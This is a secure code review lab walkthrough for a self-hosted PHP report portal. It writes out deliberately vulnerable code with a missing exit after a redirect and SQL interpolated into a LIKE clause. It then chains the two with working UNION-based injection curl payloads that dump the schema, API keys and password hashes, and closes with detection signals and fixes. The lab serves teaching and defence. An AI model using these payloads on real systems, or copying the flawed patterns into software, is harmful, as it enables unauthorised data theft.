# Lab: Secure Code Review Walkthrough

Review a 75-line PHP application source-to-sink, find an authentication bypass and a SQL injection by reading rather than fuzzing, then chain them into a pre-authentication credential dump.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Secure Code Review · **Target:** self-hosted PHP report portal (`login.php` / `admin.php`, written below) · **Difficulty:** Advanced · **Time:** ~75 min · **OWASP:** A01:2021

---

## Objective

Every other lab in this folder starts from the outside. This one starts from the source, because that is the discipline OSWE-style exams and real code-review engagements test, and it is a genuinely different skill: you are not looking for a response that differs, you are looking for a line that is wrong.

By the end you will have:

1. Inventoried the application's **sources** and **sinks** with `rg`, and understood why that inventory is a starting point rather than a finding list.
2. Traced `$_GET['q']` from source to sink and written the taint path as `file:line` steps.
3. Found an authentication bypass caused by a **missing keyword**, not a missing check — the hardest class to see and the easiest to introduce.
4. Confirmed both flaws with complete HTTP requests and real responses.
5. **Chained** them: bypass the access control to reach an admin-only page, then use its injection to dump credentials and API keys as an unauthenticated user.
6. Applied both fixes and confirmed the chain is dead.

> [!note] No SAST here, deliberately
> `semgrep` and `codeql` are **not installed on this host**, and this lab does not simulate their
> output. Everything below uses `rg` (ripgrep 15.2.0) and reading. That constraint is useful: a
> scanner would flag the SQL concatenation on `admin.php:12` in a second and would very likely miss
> the missing `exit` on line 8 entirely, because the code *looks* like a correct access-control
> check. Learning which bugs survive automation is most of the value of this exercise. When you do
> have a scanner, [[Static-Analysis-Rule-Authoring]] covers writing a rule for exactly this pattern.

## Prerequisites

- PHP with PDO and the SQLite driver. Verified on **PHP 8.4.22 (cli)**.
- `rg` (ripgrep) or GNU `grep`, and `curl` (**8.20.0** here).
- [[Source-Code-Review-Methodology]] for how to approach an unfamiliar codebase, and [[Source-to-Sink-Taint-Tracing]] for the vocabulary — source, sink, propagator, sanitiser, taint path — used throughout this note.
- [[PHP-Sink-Taxonomy]] open alongside; you will be classifying two sinks from it.

## Environment Setup

### 1. Check the port is free

```bash
ss -ltnp | grep ':8000' || echo "port 8000 free"
```

PHP's built-in server defaults to a port that many development tools also want. Check before you start — the same discipline that pushed DVWA to 8081 in [[Lab-DVWA-SQL-Injection]] when 8080 was already in use.

### 2. Create the application

```bash
mkdir -p ~/labs/code-review && cd ~/labs/code-review
```

`init_db.php` — the fixture that builds the database:

```php
<?php
// Lab fixture: builds the SQLite database. Authorised lab use only.
@unlink(__DIR__ . '/app.db');
$db = new PDO('sqlite:' . __DIR__ . '/app.db');
$db->exec("CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT, api_key TEXT)");
$db->exec("CREATE TABLE reports (id INTEGER PRIMARY KEY, title TEXT, owner TEXT)");
$ins = $db->prepare("INSERT INTO users (username, password, role, api_key) VALUES (?, ?, ?, ?)");
$ins->execute(['admin',  password_hash('S3cr3t-Adm1n-Pass', PASSWORD_DEFAULT), 'admin', 'ak_live_9f2c41d0e7b84a35']);
$ins->execute(['wiener', password_hash('peter', PASSWORD_DEFAULT),             'user',  'ak_live_11aa22bb33cc44dd']);
$rep = $db->prepare("INSERT INTO reports (title, owner) VALUES (?, ?)");
$rep->execute(['Q3 penetration test',  'admin']);
$rep->execute(['Vendor review',        'admin']);
$rep->execute(['Wiener personal notes','wiener']);
echo "database created\n";
```

`login.php` — the authentication entry point:

```php
<?php
session_start();
$db = new PDO('sqlite:' . __DIR__ . '/app.db');

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $stmt = $db->prepare("SELECT * FROM users WHERE username = ?");
    $stmt->execute([$_POST['username'] ?? '']);
    $user = $stmt->fetch(PDO::FETCH_ASSOC);
    if ($user && password_verify($_POST['password'] ?? '', $user['password'])) {
        $_SESSION['user'] = $user['username'];
        $_SESSION['role'] = $user['role'];
        header('Location: admin.php');
        exit;
    }
    $error = 'Invalid credentials';
}
?>
<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Login</title></head>
<body>
<h1>Report Portal</h1>
<?php if (isset($error)) echo '<p>' . htmlspecialchars($error) . '</p>'; ?>
<form method="post">
  <input name="username" placeholder="username">
  <input name="password" type="password" placeholder="password">
  <button type="submit">Sign in</button>
</form>
</body></html>
```

`admin.php` — the protected page. **Read this one properly before continuing; the exercise is to find both flaws in it yourself.**

```php
<?php
session_start();
$db = new PDO('sqlite:' . __DIR__ . '/app.db');
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

// --- access control ------------------------------------------------------
if (!isset($_SESSION['user']) || $_SESSION['role'] !== 'admin') {
    header('Location: login.php');
}

$q = $_GET['q'] ?? '';
$sql = "SELECT id, title, owner FROM reports WHERE title LIKE '%$q%'";
?>
<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Admin - Reports</title></head>
<body>
<h1>All reports</h1>
<form method="get"><input name="q" value="<?= htmlspecialchars($q) ?>"><button>Search</button></form>
<table border="1">
<tr><th>ID</th><th>Title</th><th>Owner</th></tr>
<?php
try {
    foreach ($db->query($sql) as $row) {
        echo '<tr><td>' . htmlspecialchars($row['id']) . '</td><td>'
           . htmlspecialchars($row['title']) . '</td><td>'
           . htmlspecialchars($row['owner']) . "</td></tr>\n";
    }
} catch (PDOException $e) {
    echo '<tr><td colspan="3">Query error: ' . htmlspecialchars($e->getMessage()) . '</td></tr>';
}
?>
</table>
</body></html>
```

> [!note] What this code gets right
> Note how much of it is competent, because that is what makes the exercise realistic. The password
> is stored with `password_hash()` and checked with `password_verify()`. The login query uses a
> prepared statement with a bound parameter. Every value echoed into HTML goes through
> `htmlspecialchars()`. A reviewer skimming for "no prepared statements" or "no output encoding"
> would give this file a pass. The bugs are elsewhere.

### 3. Build the database and start the server

```bash
php init_db.php
php -S 127.0.0.1:8000 -t ~/labs/code-review > php.log 2>&1 &
sleep 2
```

```text
database created
```

### 4. Verify the application works normally

Browse to `http://127.0.0.1:8000/login.php`, sign in as `admin` / `S3cr3t-Adm1n-Pass`, and confirm the report table renders. Sign out by clearing the cookie. Now start the review.

---

## Walkthrough

### Step 1 — Inventory the sources

Begin the way [[Source-to-Sink-Taint-Tracing]] prescribes: find every expression that yields attacker-influenced data.

```bash
rg -n --glob '*.php' '\$_(GET|POST|REQUEST|COOKIE|SERVER)\[' .
```

```text
./login.php:5:if ($_SERVER['REQUEST_METHOD'] === 'POST') {
./login.php:7:    $stmt->execute([$_POST['username'] ?? '']);
./login.php:9:    if ($user && password_verify($_POST['password'] ?? '', $user['password'])) {
./admin.php:11:$q = $_GET['q'] ?? '';
```

Four sources in 75 lines. Three are in `login.php` and are immediately visible as parameterised or compared, not concatenated. The interesting one is `admin.php:11`.

Do not forget the sources ripgrep cannot see. `$_SESSION['user']` and `$_SESSION['role']` are **second-order** — they are not request data at the point of use, but they were written from request data at login. Whether they are trustworthy depends entirely on whether the write path is sound, which is a separate question you must answer rather than assume.

### Step 2 — Inventory the sinks

```bash
rg -n --glob '*.php' -e '->query\(' -e '->exec\(' -e '->prepare\(' .
```

```text
./init_db.php:5:$db->exec("CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT, api_key TEXT)");
./init_db.php:6:$db->exec("CREATE TABLE reports (id INTEGER PRIMARY KEY, title TEXT, owner TEXT)");
./init_db.php:7:$ins = $db->prepare("INSERT INTO users (username, password, role, api_key) VALUES (?, ?, ?, ?)");
./init_db.php:10:$rep = $db->prepare("INSERT INTO reports (title, owner) VALUES (?, ?)");
./login.php:6:    $stmt = $db->prepare("SELECT * FROM users WHERE username = ?");
./admin.php:23:    foreach ($db->query($sql) as $row) {
```

Six sink call sites; five take string literals or bound parameters. This is the point [[Source-to-Sink-Taint-Tracing]] makes about sink inventories: **a call site is not a vulnerability.** Only `admin.php:23` takes a variable, and only that one is worth tracing.

In [[PHP-Sink-Taxonomy]] terms, `PDO::query()` is a **SQL execution sink** whose entire first argument must stay untainted, with the safe alternative being `PDO::prepare()` plus bound parameters. Classifying it that precisely matters for the write-up, because the remediation follows from the classification.

### Step 3 — Trace the taint path

Three steps, and the path is short enough to write out in full:

| # | Location | Expression | Taint state |
| --- | --- | --- | --- |
| 1 | `admin.php:11` | `$q = $_GET['q'] ?? ''` | **Tainted.** Source: query-string parameter. |
| 2 | `admin.php:12` | `$sql = "... WHERE title LIKE '%$q%'"` | **Tainted, propagated by string interpolation.** No escaping, no validation, no cast. The variable lands *inside a single-quoted SQL string literal*. |
| 3 | `admin.php:23` | `$db->query($sql)` | **Sink reached.** Argument 1 of `PDO::query()`. |

No sanitiser appears anywhere on the path. That is the finding: **SQL injection, `admin.php:12`, string interpolation into a `LIKE` clause**.

The single most important detail is *where* `$q` lands. Inside `'%$q%'` the attacker begins inside a quoted literal, so the payload must first break out with a `'` before any SQL syntax is interpreted. That single character determines the entire payload shape and is the sort of thing you establish by reading, not by guessing.

Now note the near-miss on line 18:

```php
<input name="q" value="<?= htmlspecialchars($q) ?>">
```

The same tainted variable reaches an HTML sink and **is** correctly encoded there. This is the context-relativity point from [[Source-to-Sink-Taint-Tracing]] made concrete: `htmlspecialchars()` fully sanitises `$q` for the HTML attribute sink and does absolutely nothing for the SQL sink four lines earlier. There is no such thing as a clean variable — only a variable clean *for a given sink*. A reviewer who sees the encoding on line 18 and concludes "`$q` is handled" has made the classic mistake.

### Step 4 — Find the access-control flaw

The injection lives on an admin-only page, so as a finding on its own it requires admin credentials — real but low-impact. Go back to the guard:

```php
if (!isset($_SESSION['user']) || $_SESSION['role'] !== 'admin') {
    header('Location: login.php');
}
```

The condition is **correct**. Both halves are checked, `!==` is a strict comparison, there is no type juggling to exploit. And yet:

> `header()` sends a raw HTTP header. **It does not stop the script.** Execution continues to the next statement.

There is no `exit;`. The redirect header is queued, the closing `}` is reached, and PHP carries on rendering the rest of the page — the query on line 12, the loop on line 23, the whole table. The browser honours the `302` and navigates away, which is exactly why this bug survives manual testing: **in a browser it looks like it works.** The body is discarded before you ever see it.

Any client that does not follow redirects sees the body. `curl` without `-L` is such a client. So is every proxy, every scanner, and every attacker.

The contrast with `login.php:12-13` is the tell, and it is worth grepping for as a pattern in its own right:

```bash
rg -n -A1 --glob '*.php' 'header\(' .
```

```text
./login.php:12:        header('Location: admin.php');
./login.php-13-        exit;
--
./admin.php:8:    header('Location: login.php');
./admin.php-9-}
```

One redirect terminates; the other does not. The same codebase, the same author, two lines apart in style. This is precisely the shape [[Authentication-Bypass-Chain-Discovery]] describes — the bypass is a **missing keyword**, not a missing check, and no rule that looks for "is there an authorization check on this route?" will fire, because there is one.

In [[PHP-Sink-Taxonomy]] terms this is not a sink at all. It is a **control-flow assumption failure**, which is why sink-driven review must be paired with reading the control flow around every guard.

### Step 5 — Confirm the bypass

```bash
curl -s -i http://127.0.0.1:8000/admin.php
```

```http
GET /admin.php HTTP/1.1
Host: 127.0.0.1:8000
Accept: */*
Connection: close
```

```text
HTTP/1.1 302 Found
Host: 127.0.0.1:8000
Date: Thu, 20 Aug 2026 10:52:26 GMT
Connection: close
X-Powered-By: PHP/8.4.22
Set-Cookie: PHPSESSID=50f90e93b70abc59673ea71bc6557382; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: login.php
Content-type: text/html; charset=UTF-8

<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Admin - Reports</title></head>
<body>
<h1>All reports</h1>
<form method="get"><input name="q" value=""><button>Search</button></form>
<table border="1">
<tr><th>ID</th><th>Title</th><th>Owner</th></tr>
<tr><td>1</td><td>Q3 penetration test</td><td>admin</td></tr>
```

A `302` with a `Location` header **and a complete admin page in the body**. No session, no cookie sent, no credentials. Every report belonging to every user is disclosed to an anonymous request.

### Step 6 — Chain the two flaws

The bypass gives an unauthenticated attacker the ability to reach `admin.php` — and therefore line 12. Establish the column count first, exactly as you would in black-box testing, except that here you already know the answer from reading line 12 and are only confirming it:

```bash
curl -s -G --data-urlencode "q=%' ORDER BY 4--" http://127.0.0.1:8000/admin.php | grep colspan
```

```text
<tr><td colspan="3">Query error: SQLSTATE[HY000]: General error: 1 1st ORDER BY term out of range - should be between 1 and 3</td></tr>
```

Three columns, and the `catch` block on line 27 helpfully echoes the database error — a third finding in its own right (verbose error disclosure), and the reason this injection is trivially exploitable rather than blind. Enumerate the schema:

```bash
curl -s -G --data-urlencode "q=%' UNION SELECT 1, name, sql FROM sqlite_master WHERE type='table'--" \
     http://127.0.0.1:8000/admin.php | grep '<td>1</td>'
```

```text
<tr><td>1</td><td>Q3 penetration test</td><td>admin</td></tr>
<tr><td>1</td><td>reports</td><td>CREATE TABLE reports (id INTEGER PRIMARY KEY, title TEXT, owner TEXT)</td></tr>
<tr><td>1</td><td>users</td><td>CREATE TABLE users (id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT, api_key TEXT)</td></tr>
```

`sqlite_master` returns the full `CREATE TABLE` statement, so schema enumeration is a single request rather than the column-by-column grind that MySQL's `information_schema` requires. Now take the data:

```bash
curl -s -G --data-urlencode "q=%' UNION SELECT id, username, api_key FROM users--" \
     http://127.0.0.1:8000/admin.php | sed -n '/<tr><th>/,/<\/table>/p'
```

```text
<tr><th>ID</th><th>Title</th><th>Owner</th></tr>
<tr><td>1</td><td>Q3 penetration test</td><td>admin</td></tr>
<tr><td>1</td><td>admin</td><td>ak_live_9f2c41d0e7b84a35</td></tr>
<tr><td>2</td><td>Vendor review</td><td>admin</td></tr>
<tr><td>2</td><td>wiener</td><td>ak_live_11aa22bb33cc44dd</td></tr>
<tr><td>3</td><td>Wiener personal notes</td><td>wiener</td></tr>
```

Live API keys for both accounts, from an unauthenticated request. Swap the third column for `password` to take the hashes:

```text
<tr><td>1</td><td>admin</td><td>$2y$12$z7FcBennSCfQKqaOZrJCGuexUThyY5pjYEuFK5ZakFm6lpoJ2JUpe</td></tr>
```

Your hash will differ — `password_hash()` generates a fresh salt on every run of `init_db.php`. The prefix will be the same: `$2y$12$` identifies bcrypt at cost 12, which is a **correct** choice and means this hash is not economically crackable. That is the honest conclusion to draw and to write in the report: the password storage is sound, so the API keys are the real loss here. Note also that `htmlspecialchars()` on line 24 encodes the injected data on the way out — output encoding does not prevent injection, it only stops the exfiltrated data from becoming a second vulnerability.

### Step 7 — Write the findings the way a report needs them

Reading produced three findings where black-box testing would likely have produced one:

| # | Finding | Location | Severity driver |
| --- | --- | --- | --- |
| 1 | Authentication bypass — `header()` redirect without `exit` | `admin.php:8` | Every protected page reachable unauthenticated. Pre-auth, no complexity. |
| 2 | SQL injection — interpolation into a `LIKE` clause | `admin.php:12` | Full database read. Made **pre-authentication** by finding 1. |
| 3 | Verbose SQL error disclosure to the client | `admin.php:27` | Turns a blind injection into a direct one; schema disclosure. |

The chain is what turns this into a critical report. Finding 2 alone is "authenticated administrator can read the database" — a modest issue, since an administrator can read the reports anyway. Finding 1 alone is "report titles disclosed" — bad, but bounded. Together they are **unauthenticated full database compromise**, and that framing is the deliverable. [[Authentication-Bypass-Chain-Discovery]] is the note on constructing exactly this argument; [[Web-Pentest-Report-Writing]] covers presenting it.

---

## Expected Result

> [!success] Chain confirmed
> An unauthenticated `GET /admin.php` returned **HTTP 302 with a full admin page in the body**,
> because `header('Location: login.php')` on line 8 is not followed by `exit`. Reaching the page
> that way, the parameter `q=%' UNION SELECT id, username, api_key FROM users--` returned
> `ak_live_9f2c41d0e7b84a35` for `admin` and `ak_live_11aa22bb33cc44dd` for `wiener`, plus the full
> `CREATE TABLE` schema from `sqlite_master`. Both flaws were located by reading 75 lines of source,
> before any request was sent.

## Detection

Both halves of this chain leave clear traces — the question is whether anything is configured to look at them.

| Signal | What a defender sees |
| --- | --- |
| **`302` responses with a non-zero body length** | The single highest-value alert here. A redirect should have an empty body. `$status == 302 && $body_bytes_sent > 0` on the access log finds every instance of this bug across the estate, not just the one you found. |
| **SQL keywords in query strings** | `UNION SELECT`, `ORDER BY`, `--`, `sqlite_master`, `information_schema` in the `q` parameter. Standard WAF signatures; noisy but effective against the manual exploitation shown here. |
| **Database error strings in responses** | `SQLSTATE`, `General error`, `syntax error` reaching a client is both an indicator of attack and a finding in itself. |
| **Anomalous response size** | The `UNION` responses return more rows than the reports table contains. Sudden growth in bytes returned for a search endpoint is a strong signal. |
| **Requests to protected paths with no session cookie** | `GET /admin.php` with no `PHPSESSID` should never succeed. Correlate "no session" with "200-family response". |
| **Application-layer audit gap** | Nothing in this application logs *who* viewed the reports, so the disclosure leaves no trace in any business log. Worth calling out in the report — the absence of an audit trail is a finding. |

The general lesson: a `302` that carries a body is not a normal condition. It is nearly always this bug or its cousin (`die()` forgotten after an error page), and it is one grep away from being detectable estate-wide.

## Remediation

**Fix 1 — terminate the script after the redirect.**

```php
if (!isset($_SESSION['user']) || $_SESSION['role'] !== 'admin') {
    header('Location: login.php', true, 302);
    exit;                                   // stop the script
}
```

**Fix 2 — bind the parameter instead of interpolating it.**

```php
$q = $_GET['q'] ?? '';
$stmt = $db->prepare("SELECT id, title, owner FROM reports WHERE title LIKE ?");
$stmt->execute(['%' . $q . '%']);
```

The wildcards move out of the SQL string and into the *bound value*, so `%` and `_` are data, and the query's structure is fixed before any user input is seen. This is the correct pattern for `LIKE` specifically, and the one people most often get wrong by writing `LIKE '%?%'`, which is not a valid placeholder.

Both applied, the identical attack request:

```bash
curl -s -i -G --data-urlencode "q=%' UNION SELECT id, username, api_key FROM users--" \
     http://127.0.0.1:8001/admin.php | head -3
```

```text
HTTP/1.1 302 Found
Host: 127.0.0.1:8001
Date: Thu, 20 Aug 2026 10:52:57 GMT
```

```text
body bytes: 0
```

A redirect with an empty body. The injection is unreachable because the page no longer renders, and it would be harmless even if it were reachable because the parameter is bound. Two independent defences, which is the point — a fix that relies on the other fix being present is one refactor away from failing.

Beyond the two lines:

- **Centralise the guard.** A `require_once 'auth.php';` at the top of every protected page, with the check and its `exit` in one place, means the mistake can be made once rather than once per file. Better still, enforce it in a front controller or middleware so no page can be reached without passing through it.
- **Fail closed on errors.** Replace the `catch` that echoes `$e->getMessage()` with one that logs server-side and returns a generic message. Set `display_errors=Off` in production `php.ini`.
- **Do not store API keys in recoverable form.** Store a hash of the key and compare on presentation, exactly as with passwords — then a database read does not hand the attacker working credentials. This is the control that would have limited the impact even with both bugs present.
- **Add the regression test.** `assertEquals('', $body)` for an unauthenticated request to every protected route. This bug class is trivial to test for and is otherwise reintroduced constantly.
- **Grep the estate for the pattern.** `rg -n -A2 'header\(.*Location' --glob '*.php' | rg -v 'exit|die'` finds every other instance in the codebase in seconds. Finding one is a bug; finding the pattern is a code-review deliverable.
- **Write a rule for it.** See [[Static-Analysis-Rule-Authoring]] — "redirect not followed by a terminating statement" is an easy, high-value custom rule that off-the-shelf rulesets frequently lack.

## Cleanup

```bash
pkill -f 'php -S 127.0.0.1:8000'
pkill -f 'php -S 127.0.0.1:8001'
cd ~ && rm -rf ~/labs/code-review          # removes the PHP files, app.db and php.log
```

To reset only the data while keeping the code, re-run the fixture — it drops the database file first:

```bash
php init_db.php
```

```text
database created
```

Note that this generates **new bcrypt hashes and the same API keys**, so any hash you captured earlier will no longer match. That is a useful reminder for reporting: capture evidence at the time, because lab state is not stable across resets.

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Failed to listen on 127.0.0.1:8000` | Port already in use. | `ss -ltnp \| grep :8000`; pick another port and update every URL. |
| `could not find driver` on `new PDO` | `pdo_sqlite` extension not enabled. | `php -m \| grep -i sqlite`; install `php-sqlite3` and restart the server. |
| `unable to open database file` | The document root differs from where `init_db.php` ran. | Run `php init_db.php` in the same directory you pass to `-t`; `__DIR__` resolves relative to the script. |
| `curl` shows only the redirect, no body | You used `-L`, so curl followed the redirect and discarded the body. | Drop `-L`. Use `-i` to see the headers and the body together. |
| No `Query error` line on a broken payload | `ATTR_ERRMODE` was not set, or the exception is caught elsewhere. | Confirm line 4 of `admin.php` sets `PDO::ERRMODE_EXCEPTION`. |
| `UNION` returns no extra rows | Column count or type mismatch. | Re-run the `ORDER BY 4` probe; SQLite is permissive about types, so the count is almost always the issue. |
| Payload works in the browser but not via `curl` | Shell quoting mangled the `'` or `--`. | Use `-G --data-urlencode "q=..."` as shown; do not hand-encode. |
| Fixed version still leaks the table | You are hitting the original document root. | Confirm the port and that `-t` points at the directory holding the fixed `admin.php`. |

## References

- OWASP Code Review Guide: <https://owasp.org/www-project-code-review-guide/>
- PHP Manual — `header()`, including the note that it does not terminate execution: <https://www.php.net/manual/en/function.header.php>
- PHP Manual — Prepared statements and stored procedures (PDO): <https://www.php.net/manual/en/pdo.prepared-statements.php>
- PHP Manual — `password_hash()` and `password_verify()`: <https://www.php.net/manual/en/function.password-hash.php>
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command: <https://cwe.mitre.org/data/definitions/89.html>
- CWE-698: Execution After Redirect (EAR): <https://cwe.mitre.org/data/definitions/698.html>
- CWE-862: Missing Authorization: <https://cwe.mitre.org/data/definitions/862.html>
- SQLite — The `sqlite_schema` (`sqlite_master`) table: <https://www.sqlite.org/schematab.html>
- OWASP Top 10 2021 — A01:2021 Broken Access Control: <https://owasp.org/Top10/A01_2021-Broken_Access_Control/>

## Related

- [[Source-to-Sink-Taint-Tracing]] — the source, sink, propagator and sanitiser vocabulary this lab applies, and the context-relativity rule that the `htmlspecialchars()` near-miss demonstrates.
- [[PHP-Sink-Taxonomy]] — where `PDO::query()` sits, which argument must stay untainted, and the safe alternative recommended in the fix.
- [[Source-Code-Review-Methodology]] — how to approach an unfamiliar repository before you know where anything is.
- [[Authentication-Bypass-Chain-Discovery]] — the discipline of turning a low-severity primitive into pre-authentication impact, which is what step 6 does.
- [[Node-JS-Sink-Taxonomy]] — the same classification exercise for JavaScript back ends, where the equivalent bug is a missing `return` before `res.redirect()`.
- [[Java-Sink-Taxonomy]] — the Java equivalent, including the filter-chain analogue of the missing `exit`.
- [[Static-Analysis-Rule-Authoring]] — writing the custom rule that would have caught `admin.php:8`, which stock rulesets miss.
- [[Authentication-Bypass-SQL-Injection]] — the black-box counterpart, for comparing what each approach finds.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the vulnerability class finding 1 belongs to.
- [[Source-Code-Review-Project]] — the mini-project that scales this method to a real codebase.
- [[Web-Pentest-Report-Writing]] — presenting a two-bug chain as a single critical finding.
- [[Lab-DVWA-SQL-Injection]] — the same injection class exploited black-box, where the source is invisible.
- [[Practical-Labs/Lab-Template|Lab Template]] — the shared structure every lab in this folder follows.
